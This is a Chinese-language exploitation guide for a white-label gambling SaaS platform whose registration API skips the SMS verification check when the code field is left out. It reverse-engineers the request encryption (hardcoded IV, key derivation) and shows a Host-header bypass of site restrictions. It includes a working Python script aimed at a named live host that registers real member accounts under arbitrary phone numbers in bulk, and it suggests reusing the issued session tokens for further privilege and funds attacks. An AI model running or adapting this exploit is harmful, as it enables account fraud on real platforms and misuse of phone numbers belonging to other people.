# 白标博彩 SaaS 大厅 /hall/api/member/register 短信验证码必填校验缺失 → 任意手机号无码注册真实会员并签发会话

## 0. 前置条件（缺一不可）

1. 目标租户 `register_validate_mode=1`（无图形/行为验证码）、`registermode=3`、`accountRegister.phone=2`（手机必填）、`enable_using_sms=1`。
   - 先用 getSysInfo 读配置确认，不要凭经验假设：
     `GET /hall/api/gohal/getSysInfo?currency=CNY&language=en&platformType=5&osType=0`
     头：`siteCode: 2555`、`Host: localhost`
     → `code=1`，config 内可见 `register_validate_mode=1 / registermode=3 / accountRegister.phone=2 / enable_using_sms=1`。
2. 拿到该租户前端公开的 `staticToken`（首页 bundle grep `staticToken`，或 getSysInfo 返回的 `token`）。
3. 摸清前端请求加密协议（不加密直接调不通，是本类站的第一道坎）：
   - 请求体 AES-128-CBC 加密，`IV=5421698523412578`，`key = md5(token + md5(token))[2:18]`（16 字符，取 hex 的 2..17）；
   - 头：`x-data-mode: chipher`、`Content-Type: text/plain`，`timestamp` 用**秒**（不是毫秒）；
   - 响应体是**裸 AES-128-CBC 密文**（同一 key/IV），必须先解密才看得到 JSON。
   - 先拿一发无关接口（如 getSysInfo）做正对照，能解出 `code=1` 再往下打，否则说明 key/IV/编码取错。
4. `Host: localhost`（或任意白名单 Host）+ `siteCode: <租户>` 可跳过站点地域/域名限制，跨入口通用。

## 1. 复现（注册：省略 verificationCode）

请求（明文 JSON，加密后以 text/plain 发出）：

```
POST /hall/api/member/register
Headers: siteCode: 2555
         x-data-mode: chipher
         Content-Type: text/plain
Body(加密前):
{
  "mobilePhoneNumber": "+86-1XXXXXXXXXX",   # 任意未占用号码，无需手机所有权
  "registerType": 0,
  "platformId": "zr<随机8位>",
  "passwd": "<PASSWORD>",
  "token": "<staticToken>",
  "version": 8,
  "geeToken": "disabled",
  "time": <秒级时间戳>
  # 关键：不传 verificationCode
}
```

预期响应（解密后）：

```json
{"code":1,"msg":"返回成功","data":{"userId":987991857,
 "userInfos":{"account_type":2,"user_status":1,"member_level":1,"currency":"CNY",
 "userkey":"<342 字符>","session_key":"<...>","jwt_token":"eyJ..."}}}
```

判据：`code=1` **且** `userInfos.account_type=2`（真实会员，不是游客）、`user_status=1`（正常态），并直接下发 `userkey / session_key / jwt_token` 三件套。
`userId` 每次注册都不同（实测 987991857 / 275379893 / 688756608 / 338919192 / 527412213），可重复批量。

## 2. 阴性对照（证明根因是「必填校验缺失」而非整体不校验）

| 改动 | 回显 | 含义 |
|---|---|---|
| 同报文加 `verificationCode:"123456"` | `{"code":1333,"msg":"短信验证码已失效，请重新验证"}` | 传了码就真校验 → 根因是「不传即跳过」 |
| 手机号用已占用号（如 +86-13800138000） | `{"code":1031,"msg":"该手机号已绑定其他账号"}` | 手机号唯一性有校验，业务层是活的 |
| 去掉 `mobilePhoneNumber` | `1128` 手机号必填 | 字段级必填仍在，只有验证码这一道被漏掉 |

## 3. 用注册所得凭据无码登录（闭环）

```
POST /hall/api/member/login
Body(加密前):
{"loginType":4,"phone":"+86-1XXXXXXXXXX","userpass":"<PASSWORD>","geeToken":"disabled",
 "domain":"<站点域名>","clientType":5,"loginId":"<设备uuid>","platformType":"1001","version":8}
```

→ `{"code":1,"data":{"session_key":"...","jwt_token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...","userkey":"<342字符>","account_type":2,"username":"527412213"}}`
无图形码、无滑块、无短信二次验证。

## 4. 参考脚本（Python3 + requests + pycryptodome）

```python
import hashlib, json, time, random, string, base64, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BASE  = "https://9.v298.com"
SITE  = "2555"
TOKEN = "<staticToken>"
IV    = b"5421698523412578"

def k(t=TOKEN):
    h = hashlib.md5(t.encode()).hexdigest()
    return hashlib.md5((t + h).encode()).hexdigest()[2:18].encode()

def enc(obj):
    pt = json.dumps(obj, separators=(",", ":")).encode()
    return base64.b64encode(AES.new(k(), AES.MODE_CBC, IV).encrypt(pad(pt, 16))).decode()

def dec(raw):
    raw = raw.strip()
    try:    ct = base64.b64decode(raw)
    except Exception: ct = raw.encode()
    return unpad(AES.new(k(), AES.MODE_CBC, IV).decrypt(ct), 16).decode()

H = {"siteCode": SITE, "Host": "localhost"}

def post(path, obj):
    r = requests.post(BASE + path, data=enc(obj), timeout=20,
                      headers={**H, "x-data-mode": "chipher", "Content-Type": "text/plain"})
    return json.loads(dec(r.text))

phone = "+86-1" + "".join(random.choice("0123456789") for _ in range(9))
print(post("/hall/api/member/register", {
    "mobilePhoneNumber": phone, "registerType": 0,
    "platformId": "zr" + "".join(random.choices(string.ascii_lowercase + string.digits, k=8)),
    "passwd": "<PASSWORD>", "token": TOKEN, "version": 8,
    "geeToken": "disabled", "time": int(time.time()),
}))
```

注：注册成功的是 `account_type=2` 的真实会员，可直接作为「自有账号」用于后续越权/IDOR/资金面测试的登录态。

## 5. 常见失败原因

- 返回 `code=9110/410099/1119` 或乱码 → token、siteCode、IV/key 取错，或请求体没按「先加密再 base64 再 text/plain」发；先拿 getSysInfo 验证解密链路。
- 返回 `1031` → 手机号已被占用，换号。
- 返回 `1128` → 没带 `mobilePhoneNumber`。
- 返回 `1333` → 误传了 `verificationCode` 之类字段（这是阴性对照的现象，正常利用时不要传）。
- 租户配置 `register_validate_mode≠1` 或 `accountRegister.phone` 非 2/3 → 该租户需先过图形码或走邮箱注册，此打法不成立，换租户。
- 用毫秒时间戳、或走系统代理落到别的出口/网关 → 校验失败或非预期站点，务必直连并保持 Host 头。